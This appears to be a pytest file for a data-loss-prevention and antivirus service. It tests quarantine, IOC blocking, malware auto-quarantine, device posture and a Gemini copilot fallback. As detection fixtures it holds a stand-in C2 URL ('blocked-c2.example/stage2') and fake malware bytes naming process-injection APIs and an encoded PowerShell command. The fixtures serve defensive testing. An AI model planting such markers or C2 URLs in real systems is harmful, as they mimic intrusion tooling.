            json={"url": "https://blocked-c2.example/stage2"},
        )
        assert blocked_scan.status_code == 201 and blocked_scan.json()["verdict"] == "malicious"

        assert client.delete(f"/api/v1/threat-intel/iocs/{ioc_id}", headers=a_hdr).status_code == 403
        assert client.delete(f"/api/v1/threat-intel/iocs/{ioc_id}", headers=adm_hdr).status_code == 200

        # 3. Quarantine Vault list + restore + admin-only delete
        (quar / "alert_0_bad1.txt").write_text("bad1", encoding="utf-8")
        (quar / "alert_0_bad2.txt").write_text("bad2", encoding="utf-8")

        v_list = client.get("/api/v1/quarantine/files", headers=a_hdr)
        assert v_list.status_code == 200 and len(v_list.json()) == 2

        restored = client.post("/api/v1/quarantine/files/alert_0_bad1.txt/restore", headers=a_hdr)
        assert restored.status_code == 200 and (prot / "bad1.txt").exists()

        assert client.delete("/api/v1/quarantine/files/alert_0_bad2.txt", headers=a_hdr).status_code == 403
        assert client.delete("/api/v1/quarantine/files/alert_0_bad2.txt", headers=adm_hdr).status_code == 200
        assert not (quar / "alert_0_bad2.txt").exists()

    get_settings.cache_clear()


def test_ai_auto_quarantine_on_virus_detection(tmp_path: Path, monkeypatch) -> None:
    from datetime import datetime, timezone
    from dlp_agent.watcher import EventProcessingWorker, QueuedFileEvent

    prot = tmp_path / "protected_files"
    quar = tmp_path / "quarantine_demo"
    prot.mkdir(parents=True, exist_ok=True)
    quar.mkdir(parents=True, exist_ok=True)

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "ai_quarantine.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_PROTECTED_DIRS", str(prot))
    monkeypatch.setenv("DLP_QUARANTINE_DIR", str(quar))
    get_settings.cache_clear()

    virus_file = prot / "invoice_trojan.pdf"
    virus_file.write_bytes(
        b"MZ\x90\x00\x03\x00VirtualAllocEx WriteProcessMemory powershell -enc SQBFAFgA"
    )
    safe_file = prot / "team_agenda.txt"
    safe_file.write_text("Weekly project standup agenda notes for sprint planning", encoding="utf-8")

    app = create_app()
    with TestClient(app) as client:
        api_hdr = {"X-API-Key": "test-api-key"}
        worker = EventProcessingWorker(
            device_id="WIN11-AI-GUARD",
            username="rsharma",
            send_fn=lambda payload: client.post("/api/v1/events", headers=api_hdr, json=payload).json(),
            stabilize_timeout_seconds=1.0,
        )

        # 1. Infected disguised file is analyzed locally by AI/ML + auto-quarantined immediately
        virus_res = worker.build_and_send_file_event(
            QueuedFileEvent(
                event_type="file_created",
                source_channel="protected_folder",
                target_path=virus_file,
                src_path=None,
                drive_letter=None,
                occurred_at=datetime.now(timezone.utc),
            )
        )
        assert virus_res is not None and virus_res["alert"] is not None
        alert = virus_res["alert"]
        assert alert["severity"] == "critical"
        assert alert["risk_score"] >= 88
        assert alert["status"] == "file_quarantined"
        assert alert["evidence"]["malware_detected"] is True
        assert alert["evidence"]["auto_quarantined"] is True
        assert not virus_file.exists()
        q_path = Path(alert["evidence"]["quarantine_record"]["quarantined_path"])
        assert q_path.exists() and q_path.parent == quar.resolve()

        # 2. Benign file remains untouched in protected_files
        safe_res = worker.build_and_send_file_event(
            QueuedFileEvent(
                event_type="file_created",
                source_channel="protected_folder",
                target_path=safe_file,
                src_path=None,
                drive_letter=None,
                occurred_at=datetime.now(timezone.utc),
            )
        )
        assert safe_res is not None
        assert safe_file.exists()

    get_settings.cache_clear()


def test_copilot_gemini_integration_and_grounded_fallback(tmp_path: Path, monkeypatch) -> None:
    import json as _json
    import httpx
    from app.database import connect_sqlite, init_db
    from app.services import answer_copilot_question

    db_path = tmp_path / "copilot_gemini.db"
    init_db(db_path)
    conn = connect_sqlite(db_path)
    try:
        # 1. Without Gemini API key -> deterministic grounded local fallback
        local_res = answer_copilot_question(conn, "Summarize posture", gemini_api_key="")
        assert local_res.provider == "local_grounded"
        assert "telemetry summary" in local_res.answer.lower()

        # 2. With Gemini API key -> calls generativelanguage.googleapis.com with redacted telemetry context
        def gem_mock(request: httpx.Request) -> httpx.Response:
            assert "generativelanguage.googleapis.com/v1beta/models/gemini-4-hydrogen:generateContent" in str(request.url)
            assert request.headers.get("x-goog-api-key") == "AQ.test-mock-gem"
            body = _json.loads(request.content.decode("utf-8"))
            assert body["generationConfig"]["thinkingConfig"]["thinkingLevel"] == "LOW"
            return httpx.Response(
                200,
                json={
                    "candidates": [
                        {
                            "content": {
                                "parts": [
                                    {
                                        "text": _json.dumps(
                                            {
                                                "answer": "Gemini 4 Hydrogen SOC summary: system secure.",
                                                "highlights": ["0 open critical alerts"],
                                                "recommended_actions": ["Keep agent running"],
                                            }
                                        )
                                    }
                                ]
                            }
                        }
                    ]
                },
            )

        with httpx.Client(transport=httpx.MockTransport(gem_mock)) as gc:
            gem_res = answer_copilot_question(
                conn,
                "Summarize posture",
                gemini_api_key="AQ.test-mock-gem",
                gemini_model="gemini-4-hydrogen",
                http_client=gc,
            )
            assert gem_res.provider == "gemini"
            assert gem_res.model == "gemini-4-hydrogen"
            assert "Gemini 4 Hydrogen SOC summary" in gem_res.answer

        # 2b. Transient 503/timeout on gemini-4-hydrogen fails over to gemini-flash-lite-latest cleanly
        def failover_mock(request: httpx.Request) -> httpx.Response:
            if "gemini-4-hydrogen" in str(request.url):
                raise httpx.ReadTimeout("slow preview endpoint")
            return httpx.Response(
                200,
                json={
                    "candidates": [
                        {
                            "content": {
                                "parts": [
                                    {
                                        "text": _json.dumps(
                                            {
                                                "answer": "Fallback Gemini Flash summary: ok.",
                                                "highlights": [],
                                                "recommended_actions": [],
                                            }
                                        )
                                    }
                                ]
                            }
                        }
                    ]
                },
            )

        with httpx.Client(transport=httpx.MockTransport(failover_mock)) as fc:
            fo_res = answer_copilot_question(
                conn,
                "Summarize posture",
                gemini_api_key="AQ.test-mock-gem",
                gemini_model="gemini-4-hydrogen",
                http_client=fc,
            )
            assert fo_res.provider == "gemini"
            assert fo_res.model == "gemini-flash-lite-latest"

        # 3. API failure gracefully falls back to local grounded engine
        def err_mock(_: httpx.Request) -> httpx.Response:
            return httpx.Response(429, json={"error": "rate_limit"})

        with httpx.Client(transport=httpx.MockTransport(err_mock)) as ec:
            fb_res = answer_copilot_question(
                conn,
                "Summarize posture",
                gemini_api_key="AQ.test-mock-gem",
                http_client=ec,
            )
            assert fb_res.provider == "local_grounded"
    finally:
        conn.close()

    monkeypatch.setenv("DLP_DATABASE_PATH", str(db_path))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_GEMINI_API_KEY", "")
    get_settings.cache_clear()
    with TestClient(create_app()) as client:
        pol = client.get("/api/v1/settings/policy", headers={"X-API-Key": "test-api-key"}).json()
        assert pol["gemini_configured"] is False
        assert pol["ai_provider"] == "local_grounded"
    get_settings.cache_clear()


def test_bootstrap_first_user_admin_flag(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "boot_admin.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_BOOTSTRAP_FIRST_USER_ADMIN", "true")
    get_settings.cache_clear()

    with TestClient(create_app()) as client:
        r1 = client.post("/api/v1/auth/register", json={"username": "owner", "password": "pass1234"})
        assert r1.status_code == 201 and r1.json()["role"] == "admin"

        r2 = client.post("/api/v1/auth/register", json={"username": "member2", "password": "pass1234"})
        assert r2.status_code == 201 and r2.json()["role"] == "analyst"

        owner_tok = client.post("/api/v1/auth/login", json={"username": "owner", "password": "pass1234"}).json()["access_token"]
        mem_tok = client.post("/api/v1/auth/login", json={"username": "member2", "password": "pass1234"}).json()["access_token"]

        assert client.post("/api/v1/history/cleanup", headers={"Authorization": f"Bearer {owner_tok}"}, json={"scope": "alerts"}).status_code == 200
        assert client.post("/api/v1/history/cleanup", headers={"Authorization": f"Bearer {mem_tok}"}, json={"scope": "alerts"}).status_code == 403
    get_settings.cache_clear()


def test_device_security_posture_and_live_notifications(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "sec_notif.db"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    get_settings.cache_clear()

    with TestClient(create_app()) as client:
        client.post("/api/v1/auth/register", json={"username": "secuser", "password": "pass1234"})
        tok = client.post("/api/v1/auth/login", json={"username": "secuser", "password": "pass1234"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Enrolling a device records connected_server, evaluates zero critical threats -> SECURE + notification
        dev = client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={
                "device_id": "PHONE-SECUSER-ANDROID",
                "device_name": "secuser Phone",
                "owner_username": "secuser",
                "os_platform": "Android",
                "protected_paths": [],
                "monitored_apps": [],
            },
        )
        assert dev.status_code == 200
        ddata = dev.json()
        assert ddata["is_secure"] is True
        assert ddata["security_status"] == "SECURE"
        assert ddata["connected_server"]

        notifs = client.get("/api/v1/notifications", headers=hdr)
        assert notifs.status_code == 200
        nlist = notifs.json()
        assert len(nlist) == 2
        assert nlist[0]["security_status"] == "SECURE"
        assert "Device Connected & Secure" in nlist[0]["title"]
        assert nlist[0]["is_read"] is False
        assert "Signed In: secuser" in nlist[1]["title"]

        # 2. QR pairing landing confirms live security verification badge & emits notification
        pair = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "Pixel Sec", "owner_username": "secuser", "os_platform": "Android"},
        ).json()
        landing = client.get(f"/pair/{pair['token']}")
        assert landing.status_code == 200 and "DEVICE VERIFIED SECURE" in landing.text
        assert len(client.get("/api/v1/notifications", headers=hdr).json()) == 3

        # 3. Critical open threat on that device switches security_status honestly to ATTENTION_REQUIRED
        ev = client.post(
            "/api/v1/events",
            headers={"X-API-Key": "test-api-key"},
            json={
                "device_id": "PHONE-SECUSER-ANDROID",
                "username": "secuser",
                "event_type": "usb_file_created",
                "source_channel": "usb_drive",
                "drive_letter": "E:",
                "file_name": "leak.csv",
                "ml_findings": {
                    "pii_entity_counts": {"IN_PAN": 2},
                    "pii_score": 90.0,
                    "pii_findings": [],
                    "content_confidential_prob": 0.9,
                    "content_top_terms": [],
                },
                "occurred_at": "2026-12-23T05:00:00Z",
            },
        )
        assert ev.status_code == 201 and ev.json()["alert"]["severity"] == "critical"
        devs = client.get("/api/v1/devices", headers=hdr).json()
        phone = next(x for x in devs if x["device_id"] == "PHONE-SECUSER-ANDROID")
        assert phone["is_secure"] is False
        assert phone["security_status"] == "ATTENTION_REQUIRED"
        assert phone["critical_alert_count"] == 1

        # 4. Mark all notifications read
        mr = client.post("/api/v1/notifications/read-all", headers=hdr)
        assert mr.status_code == 200 and mr.json()["marked_read"] >= 2
    get_settings.cache_clear()


def test_file_by_file_app_by_app_virus_count_unwanted_cleanup_and_agent_sync(
    tmp_path: Path, monkeypatch
) -> None:
    prot = tmp_path / "protected"
    quar = tmp_path / "quarantine"
    outside = tmp_path / "outside.txt"
    prot.mkdir()
    quar.mkdir()
    outside.write_text("do not delete outside root", encoding="utf-8")

    # 1. Seed a disguised executable virus, a clean report, and 2 unwanted junk files
    virus_file = prot / "fake_invoice.pdf"
    virus_file.write_bytes(
        b"MZ\x90\x00\x03\x00\x00\x00PE_HEADER VirtualAllocEx WriteProcessMemory CreateRemoteThread"
    )
    clean_file = prot / "report.txt"
    clean_file.write_text("Quarterly approved compliance report", encoding="utf-8")
    clutter_file = prot / "stale_cache.tmp"
    clutter_file.write_text("temp clutter", encoding="utf-8")
    empty_file = prot / "empty_junk.bak"
    empty_file.write_bytes(b"")

    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "scan_v2.db"))
    monkeypatch.setenv("DLP_PROTECTED_DIRS", str(prot))
    monkeypatch.setenv("DLP_QUARANTINE_DIR", str(quar))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-api-key")
    monkeypatch.setenv("DLP_JWT_SECRET", "test-jwt-secret")
    monkeypatch.setenv("DLP_ENABLE_LIVE_THREAT_INTEL", "false")
    get_settings.cache_clear()

    with TestClient(create_app()) as client:
        client.post("/api/v1/auth/register", json={"username": "scanner1", "password": "pass1234"})
        tok = client.post("/api/v1/auth/login", json={"username": "scanner1", "password": "pass1234"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}
        agent_hdr = {"X-API-Key": "test-api-key"}

        # Run full file-by-file & app-by-app device sweep
        sweep = client.post(
            "/api/v1/scanner/system-scan",
            headers=hdr,
            json={
                "auto_quarantine": True,
                "include_processes": True,
                "include_network": True,
                "include_startup": False,
                "include_user_dirs": False,
                "include_applications": True,
            },
        )
        assert sweep.status_code == 201
        sdata = sweep.json()
        assert sdata["viruses_found"] == 1
        assert sdata["viruses_prevented"] == 1
        assert len(sdata["virus_findings"]) == 1
        vf = sdata["virus_findings"][0]
        assert vf["file_name"] == "fake_invoice.pdf"
        assert vf["prevented"] is True
        assert vf["quarantined_path"]
        assert len(vf["sha256"]) == 64
        assert not virus_file.exists()

        # Check separate unwanted clutter + file-by-file + app-by-app fields
        assert sdata["unwanted_files_found"] == 2
        assert sdata["unwanted_bytes"] == len("temp clutter")
        assert len(sdata["scanned_files"]) >= 3
        statuses = {item["file_name"]: item["status"] for item in sdata["scanned_files"]}
        assert statuses["fake_invoice.pdf"] == "virus"
        assert statuses["report.txt"] == "clean"
        assert statuses["stale_cache.tmp"] == "unwanted"
        assert sdata["applications_audited"] >= 1
        assert len(sdata["applications"]) >= 1

        # Verify safety allowlist blocks clean files and outside paths
        blocked = client.post(
            "/api/v1/scanner/remove-unwanted",
            headers=hdr,
            json={
                "paths": [str(outside), str(clean_file)],
                "include_user_dirs": False,
            },
        )
        assert blocked.status_code == 200
        bdata = blocked.json()
        assert bdata["removed_count"] == 0
        assert bdata["skipped_count"] == 2
        assert outside.exists() and clean_file.exists()

        # Verify genuine unwanted file cleanup removes only junk & preserves clean_file
        cleaned = client.post(
            "/api/v1/scanner/remove-unwanted",
            headers=hdr,
            json={"include_user_dirs": False},
        )
        assert cleaned.status_code == 200
        cdata = cleaned.json()
        assert cdata["removed_count"] == 2
        assert cdata["bytes_freed"] == len("temp clutter")
        assert not clutter_file.exists() and not empty_file.exists()
        assert clean_file.exists()

        # Verify remote Windows Agent sync queue & real scan ingestion
        client.post(
            "/api/v1/devices/enroll",
            headers=agent_hdr,
            json={
                "device_id": "PC-WIN11-AGENT",
                "device_name": "Office Laptop",
                "owner_username": "scanner1",
                "os_platform": "Windows 11",
                "protected_paths": ["C:\\Users\\demo\\Docs"],
                "monitored_apps": ["rclone.exe"],
            },
        )
        queued = client.post(
            "/api/v1/scanner/system-scan",
            headers=hdr,
            json={"device_id": "PC-WIN11-AGENT", "include_user_dirs": True},
        )
        assert queued.status_code == 201
        qdata = queued.json()
        assert qdata["scan_origin"] == "pending_agent"
        cmd_id = qdata["pending_command_id"]
        assert cmd_id is not None

        cmds = client.get("/api/v1/agent/commands/PC-WIN11-AGENT", headers=agent_hdr)
        assert cmds.status_code == 200
        assert any(c["command_id"] == cmd_id and c["command_type"] == "system_scan" for c in cmds.json())

        reported = client.post(
            "/api/v1/agent/scan-report",
            headers=agent_hdr,
            json={
                "device_id": "PC-WIN11-AGENT",
                "command_id": cmd_id,
                "files_scanned": 24,
                "files_quarantined": 1,
                "viruses_found": 1,
                "viruses_prevented": 1,
                "unwanted_files_found": 2,
                "unwanted_bytes": 4096,
                "applications_audited": 18,
                "unwanted_apps_found": 1,
                "virus_findings": [
                    {
                        "file_name": "payload_dropper.exe",
                        "file_path": "C:\\Users\\demo\\Downloads\\payload_dropper.exe",
                        "sha256": "a" * 64,
                        "threat_score": 95,
                        "threat_category": "Malware / Process Injection",
                        "prevented": True,
                    }
                ],
                "applications": [
                    {"app_name": "Driver Booster", "source": "installed_program", "status": "unwanted_pua", "reason": "PUA catalog"}
                ],
            },
        )
        assert reported.status_code == 201
        rdata = reported.json()
        assert rdata["scan_origin"] == "remote_agent"
        assert rdata["target_device_id"] == "PC-WIN11-AGENT"
        assert rdata["viruses_found"] == 1 and rdata["viruses_prevented"] == 1
        assert rdata["unwanted_apps_found"] == 1

    get_settings.cache_clear()
